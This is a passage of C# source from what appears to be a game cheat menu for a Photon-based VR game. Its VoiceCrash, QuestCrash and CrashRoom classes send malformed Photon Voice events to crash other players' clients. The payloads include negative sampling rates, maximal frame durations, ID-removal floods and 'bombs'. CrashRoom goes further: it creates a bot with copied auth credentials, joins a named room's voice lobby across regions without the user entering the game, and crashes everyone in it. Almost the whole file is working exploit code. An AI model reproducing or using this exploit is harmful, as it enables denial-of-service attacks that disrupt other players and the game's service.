            foreach (Player p in voiceRoom.Players.Values)
                if (p != null && !mappedVoice.Contains(p.ActorNumber)) unmappedVoice.Add(p.ActorNumber);

            if (unmapped.Count == 1 && unmappedVoice.Count == 1)
                _actorMap[unmapped[0]] = unmappedVoice[0];
        }

        public static int FindViewForMainActor(int mainActor)
        {
            if (mainActor <= 0) return -1;

            if (Time.realtimeSinceStartup - _viewCacheStamp > ViewCacheTtl)
            {
                _viewCache.Clear();
                _viewCacheStamp = Time.realtimeSinceStartup;
            }

            if (_viewCache.TryGetValue(mainActor, out int cached)) return cached;

            int best = -1;
            try
            {
                foreach (PhotonView pv in PhotonNetwork.PhotonViewCollection)
                {
                    if (pv == null || pv.ViewID <= 0 || pv.Owner == null) continue;
                    if (pv.Owner.ActorNumber != mainActor) continue;
                    if (pv.GetComponent<PhotonVoiceView>() != null) { best = pv.ViewID; break; }
                    if (best <= 0) best = pv.ViewID;
                }
            }
            catch { }

            _viewCache[mainActor] = best;
            return best;
        }

        private static List<LocalVoice> LocalVoices(PhotonVoiceNetwork pvn)
        {
            try { return pvn.VoiceClient.LocalVoices.Where(v => v != null).ToList(); }
            catch { return new List<LocalVoice>(); }
        }

        private static byte ChannelFor(Codec codec)
        {
            if (_codecValues == null) _codecValues = (Codec[])Enum.GetValues(typeof(Codec));
            int idx = Array.IndexOf(_codecValues, codec);
            return (byte)(1 + (idx < 0 ? 0 : idx));
        }

        private static byte FallbackId(LocalVoice v)
        {
            byte b = (byte)(v.ID + 137);
            return b == 0 ? (byte)137 : b;
        }

        private static Dictionary<byte, object> BuildInfo(LocalVoice local, byte voiceId, int viewId)
        {
            VoiceInfo info = local.Info;
            return new Dictionary<byte, object>
            {
                { 1, voiceId },
                { 12, info.Codec },
                { 2, info.SamplingRate },
                { 3, info.Channels },
                { 4, FrameDurationUs },
                { 5, info.Bitrate },
                { 6, info.Width },
                { 7, info.Height },
                { 8, info.FPS },
                { 9, info.KeyFrameInt },
                { 10, viewId },
                { 11, local.EvNumber }
            };
        }

        private sealed class CodecBatch
        {
            public byte Channel;
            public object[] IdPayload;
            public object[] InfoPayload;
        }

        private static List<CodecBatch> BuildBatches(List<LocalVoice> voices, int viewHint)
        {
            var batches = new List<CodecBatch>();
            foreach (var group in voices.GroupBy(v => v.Info.Codec))
            {
                var list = group.ToList();

                var ids = new List<byte>();
                foreach (var v in list) { ids.Add(v.ID); ids.Add(FallbackId(v)); }

                var infos = new List<object>();
                foreach (var v in list)
                {
                    int ud = v.Info.UserData is int i ? i : -1;
                    infos.Add(BuildInfo(v, v.ID, ud));
                    if (viewHint > 0 && viewHint != ud)
                        infos.Add(BuildInfo(v, v.ID, viewHint));
                    infos.Add(BuildInfo(v, FallbackId(v), viewHint > 0 ? viewHint : ud));
                }

                batches.Add(new CodecBatch
                {
                    Channel = ChannelFor(group.Key),
                    IdPayload = new object[] { (byte)0, (byte)2, ids.Distinct().ToArray() },
                    InfoPayload = new object[] { (byte)0, (byte)1, infos.ToArray() }
                });
            }
            return batches;
        }

        private static int[] AllVoiceTargets()
        {
            PhotonVoiceNetwork instance = PhotonVoiceNetwork.Instance;
            if (instance?.Client?.CurrentRoom == null) return null;

            Photon.Realtime.Room room = instance.Client.CurrentRoom;
            int me = instance.Client.LocalPlayer?.ActorNumber ?? -1;
            var targets = new List<int>((int)room.PlayerCount);
            foreach (Player p in room.Players.Values)
                if (p != null && p.ActorNumber != me) targets.Add(p.ActorNumber);

            return targets.Count > 0 ? targets.ToArray() : null;
        }

        public static void FireBurst(int targetMainActor, int count)
        {
            if (count <= 0) return;
            PhotonVoiceNetwork instance = PhotonVoiceNetwork.Instance;
            if (instance?.Client == null || !instance.Client.InRoom) return;

            int[] targets;
            int viewHint;
            if (targetMainActor == 0)
            {
                targets = AllVoiceTargets();
                if (targets == null) return;
                viewHint = -1;
            }
            else
            {
                int voiceActor = MainToVoiceActor(targetMainActor);
                if (voiceActor <= 0) return;
                targets = new[] { voiceActor };
                viewHint = FindViewForMainActor(targetMainActor);
            }

            List<LocalVoice> voices = LocalVoices(instance);
            if (voices.Count == 0) return;

            List<CodecBatch> batches = BuildBatches(voices, viewHint);
            if (batches.Count == 0) return;

            LoadBalancingTransport transport = instance.Client;
            var opts = new RaiseEventOptions { TargetActors = targets };

            for (int i = 0; i < count; i++)
            {
                foreach (var batch in batches)
                {
                    var send = new SendOptions { Reliability = true, Channel = batch.Channel };
                    try
                    {
                        transport.OpRaiseEvent(202, batch.IdPayload, opts, send);
                        transport.OpRaiseEvent(202, batch.InfoPayload, opts, send);
                    }
                    catch { return; }
                }
            }

            try { transport.LoadBalancingPeer.SendOutgoingCommands(); } catch { }
        }

        public static bool FireBurstToActors(int[] voiceTargets, int count)
        {
            if (count <= 0 || voiceTargets == null || voiceTargets.Length == 0) return false;
            PhotonVoiceNetwork instance = PhotonVoiceNetwork.Instance;
            if (instance?.Client == null || !instance.Client.InRoom) return false;

            List<LocalVoice> voices = LocalVoices(instance);
            if (voices.Count == 0) return false;

            List<CodecBatch> batches = BuildBatches(voices, -1);
            if (batches.Count == 0) return false;

            LoadBalancingTransport transport = instance.Client;
            var opts = new RaiseEventOptions { TargetActors = voiceTargets };

            for (int i = 0; i < count; i++)
            {
                foreach (var batch in batches)
                {
                    var send = new SendOptions { Reliability = true, Channel = batch.Channel };
                    try
                    {
                        transport.OpRaiseEvent(202, batch.IdPayload, opts, send);
                        transport.OpRaiseEvent(202, batch.InfoPayload, opts, send);
                    }
                    catch { return false; }
                }
            }

            try { transport.LoadBalancingPeer.SendOutgoingCommands(); } catch { }
            return true;
        }

        public static void FireLagPulse(int targetMainActor, int count)
        {
            if (count <= 0) return;
            PhotonVoiceNetwork instance = PhotonVoiceNetwork.Instance;
            if (instance?.Client == null || !instance.Client.InRoom) return;

            int[] targets;
            int viewHint;
            if (targetMainActor == 0)
            {
                targets = AllVoiceTargets();
                if (targets == null) return;
                viewHint = -1;
            }
            else
            {
                int voiceActor = MainToVoiceActor(targetMainActor);
                if (voiceActor <= 0) return;
                targets = new[] { voiceActor };
                viewHint = FindViewForMainActor(targetMainActor);
            }

            List<LocalVoice> voices = LocalVoices(instance);
            if (voices.Count == 0) return;

            LocalVoice v = voices[0];
            int ud = v.Info.UserData is int i ? i : -1;
            int view = viewHint > 0 ? viewHint : ud;

            VoiceInfo info = v.Info;
            var infoDict = new Dictionary<byte, object>
            {
                { 1, v.ID },
                { 12, info.Codec },
                { 2, info.SamplingRate },
                { 3, info.Channels },
                { 4, 20000 },
                { 5, info.Bitrate },
                { 6, info.Width },
                { 7, info.Height },
                { 8, info.FPS },
                { 9, info.KeyFrameInt },
                { 10, view },
                { 11, v.EvNumber }
            };

            object[] idPayload = new object[] { (byte)0, (byte)2, new byte[] { v.ID } };
            object[] infoPayload = new object[] { (byte)0, (byte)1, new object[] { infoDict } };

            LoadBalancingTransport transport = instance.Client;
            var opts = new RaiseEventOptions { TargetActors = targets };
            byte channel = ChannelFor(info.Codec);

            for (int n = 0; n < count; n++)
            {
                var send = new SendOptions { Reliability = true, Channel = channel };
                try
                {
                    transport.OpRaiseEvent(202, idPayload, opts, send);
                    transport.OpRaiseEvent(202, infoPayload, opts, send);
                }
                catch { return; }
            }

            try { transport.LoadBalancingPeer.SendOutgoingCommands(); } catch { }
        }
    }

    public static class QuestCrash
    {
        private const int QuestSamplingRate = -1073741816;
        private const int QuestFrameDurationUs = -1000000;
        private const int QuestChannels = 1;
        private const int QuestBitrate = 20000;
        private const float CrashRetryAfter = 10f;

        private static readonly Dictionary<int, float> _crashedAt = new Dictionary<int, float>();

        private static Recorder _recorder;
        private static bool _recorderWasRecording;
        private static bool _recorderStopped;


        private static int LocalVoiceViewId()
        {
            try
            {
                VRRig rig = References.LocalRig;
                if (rig != null && rig.myPhotonVoiceView != null)
                {
                    PhotonView view = rig.myPhotonVoiceView.GetComponent<PhotonView>();
                    if (view != null && view.ViewID > 0) return view.ViewID;
                }
            }
            catch { }
            return 0;
        }

        private static void StopRecorder(PhotonVoiceNetwork instance)
        {
            try
            {
                if (_recorder == null) _recorder = instance.PrimaryRecorder;
                if (_recorder == null) return;
                if (!_recorderStopped)
                {
                    _recorderWasRecording = _recorder.IsRecording;
                    _recorderStopped = true;
                }
                _recorder.AutoStart = false;
                if (_recorder.IsRecording) _recorder.StopRecording();
            }
            catch { }
        }

        private static void RestoreRecorderLater()
        {
            try { Coroutines.instance.StartCoroutine(RestoreRecorder()); } catch { }
        }

        private static IEnumerator RestoreRecorder()
        {
            yield return new WaitForSeconds(1.5f);
            try
            {
                if (_recorder != null && _recorderWasRecording && !_recorder.IsRecording)
                {
                    _recorder.AutoStart = true;
                    _recorder.StartRecording();
                }
            }
            catch { }
            finally { _recorderStopped = false; }
        }
        private static Dictionary<byte, object> BuildQuestInfo(byte voiceId, int viewId, byte ev)
        {
            return new Dictionary<byte, object>
            {
                { 1, voiceId },
                { 12, Codec.AudioOpus },
                { 2, QuestSamplingRate },
                { 3, QuestChannels },
                { 4, QuestFrameDurationUs },
                { 5, QuestBitrate },
                { 6, 0 },
                { 7, 0 },
                { 8, 0 },
                { 9, 0 },
                { 10, viewId },
                { 11, ev }
            };
        }

        private static int[] AllVoiceTargets()
        {
            PhotonVoiceNetwork instance = PhotonVoiceNetwork.Instance;
            if (instance?.Client?.CurrentRoom == null) return null;

            Photon.Realtime.Room room = instance.Client.CurrentRoom;
            int me = instance.Client.LocalPlayer?.ActorNumber ?? -1;
            var targets = new List<int>((int)room.PlayerCount);
            foreach (Player p in room.Players.Values)
                if (p != null && p.ActorNumber != me) targets.Add(p.ActorNumber);

            return targets.Count > 0 ? targets.ToArray() : null;
        }

        public static void FireBurst(int targetMainActor, int count)
        {
            PhotonVoiceNetwork instance = PhotonVoiceNetwork.Instance;
            if (instance?.Client == null || !instance.Client.InRoom) return;

            int[] targets;
            if (targetMainActor == 0)
            {
                targets = AllVoiceTargets();
                if (targets == null) return;
            }
            else
            {
                int va = VoiceCrash.MainToVoiceActor(targetMainActor);
                if (va <= 0) return;
                targets = new[] { va };
            }

            float now = Time.realtimeSinceStartup;
            var fresh = new List<int>(targets.Length);
            foreach (int t in targets)
            {
                if (_crashedAt.TryGetValue(t, out float at) && now - at < CrashRetryAfter) continue;
                _crashedAt[t] = now;
                fresh.Add(t);
            }
            if (fresh.Count == 0) return;

            List<LocalVoice> voices;
            try { voices = instance.VoiceClient.LocalVoices.Where(v => v != null).ToList(); }
            catch { return; }
            if (voices.Count == 0) return;

            LocalVoice local = voices[0];
            int viewId = LocalVoiceViewId();
            if (viewId <= 0 && local.Info.UserData is int ud) viewId = ud;
            if (viewId <= 0) return;

            StopRecorder(instance);

            LoadBalancingTransport transport = instance.Client;
            var opts = new RaiseEventOptions { TargetActors = fresh.ToArray() };
            byte[] allIds = new byte[256];
            for (int i = 0; i < 256; i++) allIds[i] = (byte)i;
            object[] removePayload = { (byte)0, (byte)2, allIds };
            object[] infoPayload = { (byte)0, (byte)1, new object[] { BuildQuestInfo(local.ID, viewId, local.EvNumber) } };
            try
            {
                transport.OpRaiseEvent(202, removePayload, opts, SendOptions.SendReliable);
                transport.OpRaiseEvent(202, infoPayload, opts, SendOptions.SendReliable);
            }
            catch { }

            try { transport.LoadBalancingPeer.SendOutgoingCommands(); } catch { }
            RestoreRecorderLater();
        }

        public static bool FireBurstToActors(int[] voiceTargets)
        {
            if (voiceTargets == null || voiceTargets.Length == 0) return false;
            PhotonVoiceNetwork instance = PhotonVoiceNetwork.Instance;
            if (instance?.Client == null || !instance.Client.InRoom) return false;

            List<LocalVoice> voices;
            try { voices = instance.VoiceClient.LocalVoices.Where(v => v != null).ToList(); }
            catch { return false; }
            if (voices.Count == 0) return false;

            LocalVoice local = voices[0];
            int viewId = LocalVoiceViewId();
            if (viewId <= 0 && local.Info.UserData is int ud) viewId = ud;
            if (viewId <= 0) return false;

            StopRecorder(instance);

            LoadBalancingTransport transport = instance.Client;
            var opts = new RaiseEventOptions { TargetActors = voiceTargets };
            byte[] allIds = new byte[256];
            for (int i = 0; i < 256; i++) allIds[i] = (byte)i;
            object[] removePayload = { (byte)0, (byte)2, allIds };
            object[] infoPayload = { (byte)0, (byte)1, new object[] { BuildQuestInfo(local.ID, viewId, local.EvNumber) } };
            try
            {
                transport.OpRaiseEvent(202, removePayload, opts, SendOptions.SendReliable);
                transport.OpRaiseEvent(202, infoPayload, opts, SendOptions.SendReliable);
            }
            catch { return false; }

            try { transport.LoadBalancingPeer.SendOutgoingCommands(); } catch { }
            RestoreRecorderLater();
            return true;
        }
    }

    public static class CrashRoom
    {
        private const byte VoiceEventCode = 202;
        private const int JoinRoomOperation = 226;
        private const int SprayWindow = 200;
        private const int SprayBatch = 8;

        private static readonly int[][] Bombs =
        {
            new[] { 0, 16000, 2000000, 20000, 16000 },
            new[] { 1, 16000, 200000, 20000, 16000 },
            new[] { 2, 16000, 2, int.MaxValue, 16000 },
            new[] { 3, 16000, 2, int.MaxValue, 16000 },
            new[] { 4, 16000, 6000000, 20000, 16000 },
            new[] { 5, 16000, 2, int.MaxValue, 16000 }
        };

        private static bool _running;

        public static void Prompt()
        {
            iiMenu.Frontend.Prompts.PromptText(
                "What room should be crashed? You will not join their game.",
                () =>
                {
                    string code = iiMenu.Frontend.Keyboard.keyboardInput;
                    if (string.IsNullOrWhiteSpace(code))
                    {
                        Notifications.SendFormat("red", "ERROR", "You must enter a room code.");
                        return;
                    }

                    Coroutines.instance.StartCoroutine(CrashRoutine(code.Trim().ToUpperInvariant()));
                }, null, "Done", "Cancel");
        }

        private static IEnumerator CrashRoutine(string roomCode)
        {
            if (_running)
            {
                Notifications.SendFormat("yellow", "CRASH ROOM", "A room crash is already running.");
                yield break;
            }

            string suffix = PhotonVoiceNetwork.VoiceRoomNameSuffix;
            if (roomCode.EndsWith(suffix))
                roomCode = roomCode.Substring(0, roomCode.Length - suffix.Length);

            AuthenticationValues auth = null;
            try { auth = PhotonNetwork.AuthValues?.CopyTo(new AuthenticationValues()); } catch { }

            if (auth == null)
            {
                Notifications.SendFormat("red", "ERROR", "Photon auth is not ready. Join any room once, then try again.");
                yield break;
            }

            _running = true;

            int localViewId = GetLocalVoiceViewId();

            PhotonVoiceNetwork voice = null;
            bool touchedVoice = false;
            bool prevAutoConnect = true;
            bool prevAutoLeave = true;
            bool rejoinVoice = false;

            if (PhotonNetwork.InRoom)
            {
                voice = ManagerRegistry.PhotonVoiceNetwork;
                if (voice != null && voice.Client != null)
                {
                    prevAutoConnect = voice.AutoConnectAndJoin;
                    prevAutoLeave = voice.AutoLeaveAndDisconnect;
                    touchedVoice = true;

                    try
                    {
                        voice.AutoConnectAndJoin = false;
                        voice.AutoLeaveAndDisconnect = false;

                        if (voice.Client.State != ClientState.Disconnected)
                        {
                            rejoinVoice = true;
                            voice.Client.Disconnect();
                        }
                    }
                    catch { }

                    if (rejoinVoice)
                    {
                        float voiceDeadline = Time.time + 5f;
                        while (voice != null && voice.Client != null &&
                               voice.Client.State != ClientState.Disconnected && Time.time < voiceDeadline)
                            yield return null;
                    }
                }
            }

            LoadBalancingTransport bot = null;
            string joinedRegion = null;

            foreach (string region in BuildRegions())
            {
                bot = new LoadBalancingTransport();
                bot.ClientType = ClientAppType.Voice;
                bot.AuthValues = auth;

                try { bot.SerializationProtocol = PhotonNetwork.NetworkingClient.SerializationProtocol; } catch { }
                try { bot.EncryptionMode = PhotonNetwork.NetworkingClient.EncryptionMode; } catch { }
                try { bot.AuthMode = PhotonNetwork.NetworkingClient.AuthMode; } catch { }

                AppSettings baseSettings = PhotonNetwork.PhotonServerSettings.AppSettings;
                AppSettings settings = new AppSettings
                {
                    AppIdRealtime = baseSettings.AppIdRealtime,
                    AppIdVoice = string.IsNullOrEmpty(baseSettings.AppIdVoice) ? baseSettings.AppIdRealtime : baseSettings.AppIdVoice,
                    AppVersion = baseSettings.AppVersion,
                    FixedRegion = region,
                    UseNameServer = baseSettings.UseNameServer
                };

                bool joinFailed = false;
                bot.OpResponseReceived += (OperationResponse response) =>
                {
                    if (response.OperationCode == JoinRoomOperation && response.ReturnCode != 0)
                        joinFailed = true;
                };

                bool started = false;
                try { bot.ConnectUsingSettings(settings); started = true; } catch { }

                bool connected = false;
                if (started)
                {
                    float deadline = Time.time + 8f;
                    while (bot != null && bot.State != ClientState.ConnectedToMasterServer &&
                           bot.State != ClientState.Disconnected && Time.time < deadline)
                    {
                        bot.Service();
                        yield return null;
                    }

                    connected = bot != null && bot.State == ClientState.ConnectedToMasterServer;
                }

                if (!connected)
                {
                    DisposeBot(bot);
                    bot = null;
                    continue;
                }

                try { bot.OpJoinRoom(new EnterRoomParams { RoomName = roomCode + suffix }); }
                catch { }

                float joinDeadline = Time.time + 8f;
                while (bot != null && !bot.InRoom && !joinFailed &&
                       bot.State != ClientState.Disconnected && Time.time < joinDeadline)
                {
                    bot.Service();
                    yield return null;
                }

                if (bot != null && bot.InRoom)
                {
                    joinedRegion = region;
                    break;
                }

                DisposeBot(bot);
                bot = null;
            }

            if (bot == null || joinedRegion == null)
            {
                Notifications.SendFormat("red", "CRASH ROOM", $"Could not find {roomCode} in any region.");
                RestoreLocalVoice(voice, touchedVoice, prevAutoConnect, prevAutoLeave, rejoinVoice);
                _running = false;
                yield break;
            }

            List<int> actors = new List<int>();
            try
            {
                foreach (Player player in bot.CurrentRoom.Players.Values)
                {
                    if (player != null && player.ActorNumber != bot.LocalPlayer.ActorNumber && !player.IsInactive)
                        actors.Add(player.ActorNumber);
                }
            }
            catch { }

            if (actors.Count == 0)
            {
                Notifications.SendFormat("yellow", "CRASH ROOM", $"{roomCode}'s voice lobby is empty.");
                DisposeBot(bot);
                RestoreLocalVoice(voice, touchedVoice, prevAutoConnect, prevAutoLeave, rejoinVoice);
                _running = false;
                yield break;
            }

            int[] targets = actors.ToArray();
            List<int> guesses = BuildSprayGuesses(targets);

            Notifications.SendFormat("purple", "CRASH ROOM",
                $"Joined {roomCode}'s voice lobby ({joinedRegion}, {targets.Length} player(s)). Crashing...");

            yield return Wait(bot, 0.5f);

            int userData = localViewId > 0 ? localViewId : guesses.Count > 0 ? guesses[0] * 1000 + 1 : 1;

            for (int pass = 0; pass < 2; pass++)
            {
                if (guesses.Count > 0)
                    yield return Spray(bot, targets, guesses);

                SendBombs(bot, targets, userData);
                yield return Wait(bot, 0.35f);

                SendClear(bot, targets);
                yield return Wait(bot, 0.5f);

                if (bot == null || !bot.InRoom)
                    break;
            }

            if (bot != null && bot.InRoom)
                Notifications.SendFormat("green", "CRASH ROOM", $"Crashed {targets.Length} player(s) in {roomCode}.");

            DisposeBot(bot);
            RestoreLocalVoice(voice, touchedVoice, prevAutoConnect, prevAutoLeave, rejoinVoice);
            _running = false;
        }

        private static void RestoreLocalVoice(PhotonVoiceNetwork voice, bool touched, bool autoConnect, bool autoLeave, bool rejoin)
        {
            if (!touched || voice == null)
                return;

            try { voice.AutoConnectAndJoin = autoConnect; } catch { }
            try { voice.AutoLeaveAndDisconnect = autoLeave; } catch { }

            if (rejoin)
            {
                try { voice.ConnectAndJoinRoom(); } catch { }
            }
        }

        private static IEnumerator Spray(LoadBalancingTransport bot, int[] targets, List<int> guesses)
        {
            for (int start = 0; start < guesses.Count; start += SprayBatch)
            {
                int count = Math.Min(SprayBatch, guesses.Count - start);
                object[] infos = new object[count];

                for (int i = 0; i < count; i++)
                {
                    int guess = guesses[start + i];
                    int viewId = guess * 1000 + 1;
                    byte voiceId = (byte)(1 + start + i);

                    infos[i] = new Dictionary<byte, object>
                    {
                        { 1, voiceId },
                        { 2, 16000 },
                        { 3, 2 },
                        { 4, int.MaxValue },
                        { 5, 16000 },
                        { 6, 0 },
                        { 7, 0 },
                        { 8, 0 },
                        { 9, 0 },
                        { 10, viewId },
                        { 11, (byte)0 },
                        { 12, Codec.AudioOpus }
                    };
                }

                object[] payload = { (byte)0, (byte)1, infos };

                try
                {
                    bot.OpRaiseEvent(VoiceEventCode, payload,
                        new RaiseEventOptions { TargetActors = targets }, SendOptions.SendReliable);
                }
                catch { }

                Flush(bot);
                yield return Wait(bot, 0.05f);

                if (bot == null || !bot.InRoom)
                    yield break;
            }
        }

        private static void SendBombs(LoadBalancingTransport bot, int[] targets, int userData)
        {
            foreach (int[] bomb in Bombs)
            {
                Dictionary<byte, object> info = new Dictionary<byte, object>
                {
                    { 1, (byte)(200 + bomb[0]) },
                    { 2, bomb[1] },
                    { 3, bomb[2] },
                    { 4, bomb[3] },
                    { 5, bomb[4] },
                    { 6, 0 },
                    { 7, 0 },
                    { 8, 0 },
                    { 9, 0 },
                    { 10, userData },
                    { 11, (byte)0 },
                    { 12, Codec.AudioOpus }
                };

                object[] payload = { (byte)0, (byte)1, new object[] { info } };

                try
                {
                    bot.OpRaiseEvent(VoiceEventCode, payload,
                        new RaiseEventOptions { TargetActors = targets }, SendOptions.SendReliable);
                }
                catch { }
            }

            Flush(bot);
        }

        private static void SendClear(LoadBalancingTransport bot, int[] targets)
        {
            byte[] ids = new byte[255];
            for (int i = 0; i < ids.Length; i++)
                ids[i] = (byte)(i + 1);

            object[] payload = { (byte)0, (byte)2, ids };

            try
            {
                bot.OpRaiseEvent(VoiceEventCode, payload,
                    new RaiseEventOptions { TargetActors = targets }, SendOptions.SendReliable);
            }
            catch { }

            Flush(bot);
        }

        private static IEnumerator Wait(LoadBalancingTransport bot, float seconds)
        {
            float end = Time.time + seconds;
            while (bot != null && Time.time < end)
            {
                bot.Service();
                yield return null;
            }
        }

        private static void Flush(LoadBalancingTransport bot)
        {
            try
            {
                while (bot.LoadBalancingPeer.SendOutgoingCommands()) { }
            }
            catch { }
        }

        private static void DisposeBot(LoadBalancingTransport bot)
        {
            if (bot == null)
                return;

            try { if (bot.InRoom) bot.OpLeaveRoom(false); } catch { }
            try { bot.Service(); } catch { }
            try { bot.Disconnect(); } catch { }
            try { bot.Dispose(); } catch { }
        }

        private static List<int> BuildSprayGuesses(int[] targets)
        {
            List<int> guesses = new List<int>();
            if (targets == null || targets.Length == 0)
                return guesses;

            int lowest = targets.Min();
            for (int offset = -SprayWindow; offset <= SprayWindow; offset++)
            {
                int guess = lowest + offset;
                if (guess <= 0 || guesses.Contains(guess))
                    continue;

                guesses.Add(guess);
                if (guesses.Count >= 250)
                    break;
            }

            return guesses;
        }

        private static List<string> BuildRegions()
        {
            List<string> regions = new List<string>();

            try
            {
                string current = PhotonNetwork.CloudRegion;
                if (!string.IsNullOrEmpty(current))
                {
                    int slash = current.IndexOf('/');
                    if (slash > 0)
                        current = current.Substring(0, slash);
                    if (!string.IsNullOrEmpty(current))
                        regions.Add(current);
                }
            }
            catch { }

            foreach (string region in new[] { "us", "eu", "usw" })
                if (!regions.Contains(region))
                    regions.Add(region);

            return regions;
        }

        private static int GetLocalVoiceViewId()
        {
            try
            {
                VRRig rig = References.LocalRig;
                if (rig != null && rig.myPhotonVoiceView != null)
                {
                    PhotonView view = rig.myPhotonVoiceView.GetComponent<PhotonView>();
                    if (view != null && view.ViewID > 0)
                        return view.ViewID;
                }
            }
            catch { }

            try
            {
                foreach (PhotonView view in PhotonNetwork.PhotonViewCollection)
                {
                    if (view != null && view.ViewID > 0 && view.Owner != null && view.Owner.IsLocal &&
                        view.GetComponent<PhotonVoiceView>() != null)
                        return view.ViewID;
                }
            }
            catch { }

            return 0;
        }
    }
    }
}
